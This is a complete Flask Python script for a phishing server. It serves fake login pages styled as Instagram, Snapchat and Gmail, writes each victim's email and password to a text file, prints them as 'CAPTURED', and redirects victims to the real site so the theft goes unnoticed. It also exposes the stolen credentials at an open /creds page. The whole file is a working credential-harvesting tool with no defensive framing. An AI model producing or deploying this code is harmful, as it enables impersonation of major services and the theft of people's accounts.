from flask import Flask, request, redirect
import datetime
import os

app = Flask(__name__)

# ===================== INSTAGRAM =====================
@app.route('/')
@app.route('/instagram')
def instagram():
    return '''<!DOCTYPE html>
<html>
<head><title>Instagram</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#fafafa;display:flex;justify-content:center;align-items:center;height:100vh}
.login-box{background:white;border:1px solid #dbdbdb;padding:40px 30px;width:350px;text-align:center}
.logo{font-size:40px;font-weight:600;margin-bottom:30px;font-family:cursive}
input{width:100%;padding:9px;margin:4px 0;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:12px}
button{background:#0095f6;color:white;padding:8px;border:none;border-radius:8px;width:100%;font-size:14px;font-weight:600;cursor:pointer;margin-top:12px}
</style></head>
<body>
<div class="login-box">
<div class="logo">Instagram</div>
<form action="/login" method="POST">
<input type="text" name="email" placeholder="Phone number, username, or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form></div></body></html>'''

# ===================== SNAPCHAT =====================
@app.route('/snapchat')
def snapchat():
    return '''<!DOCTYPE html>
<html>
<head><title>Snapchat</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#fffc00;display:flex;justify-content:center;align-items:center;height:100vh}
.login-box{background:white;border-radius:20px;padding:40px 30px;width:360px;text-align:center;box-shadow:0 4px 20px rgba(0,0,0,0.1)}
.logo{font-size:36px;font-weight:bold;color:#111}
h2{font-size:24px;color:#111}
input{width:100%;padding:15px;margin:6px 0;border:2px solid #ddd;border-radius:12px;font-size:16px;background:#f7f7f7}
button{background:#111;color:white;padding:15px;border:none;border-radius:50px;width:100%;font-size:16px;font-weight:600;cursor:pointer;margin-top:15px}
</style></head>
<body>
<div class="login-box">
<div class="logo">👻 Snapchat</div>
<h2>Log in</h2>
<p style="color:#555">to see what your friends are sharing</p>
<form action="/login" method="POST">
<input type="text" name="email" placeholder="Username or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
</form></div></body></html>'''

# ===================== GMAIL =====================
@app.route('/gmail')
def gmail():
    return '''<!DOCTYPE html>
<html>
<head><title>Gmail - Sign In</title>
<style>
body{font-family:Arial,sans-serif;background:#f1f1f1;display:flex;justify-content:center;align-items:center;height:100vh}
.card{background:white;padding:40px;border-radius:8px;width:400px}
h1{text-align:center;color:#202124}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #dadce0;border-radius:4px;font-size:16px}
button{background:#1a73e8;color:white;padding:12px;border:none;border-radius:4px;width:100%;font-size:16px;cursor:pointer}
</style></head>
<body>
<div class="card">
<h1>Google</h1>
<h2 style="color:#5f6368;font-size:18px;text-align:center">Sign in</h2>
<form method="POST" action="/login">
<input type="email" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required><br><br>
<button type="submit">Sign in</button>
</form></div></body></html>'''

# ===================== LOGIN HANDLER =====================
@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')
    referrer = request.referrer or "Unknown"

    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    # Save to file
    with open('captured_creds.txt', 'a') as f:
        f.write(f"[{timestamp}] | Email: {email} | Password: {password}\n")
    
    # Print to terminal
    print(f"[+] CAPTURED: {email} | {password}")
    
    # REAL REDIRECT - user ka real account khulega
    if 'snapchat' in referrer:
        return redirect('https://www.snapchat.com')
    elif 'gmail' in referrer:
        return redirect('https://accounts.google.com')
    else:
        return redirect('https://www.instagram.com')

# ===================== VIEW CREDS =====================
@app.route('/creds')
def view_creds():
    if os.path.exists('captured_creds.txt'):
        with open('captured_creds.txt', 'r') as f:
            data = f.read()
        return f"<pre>{data}</pre>" if data else "No credentials yet."
    return "No credentials captured yet."

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)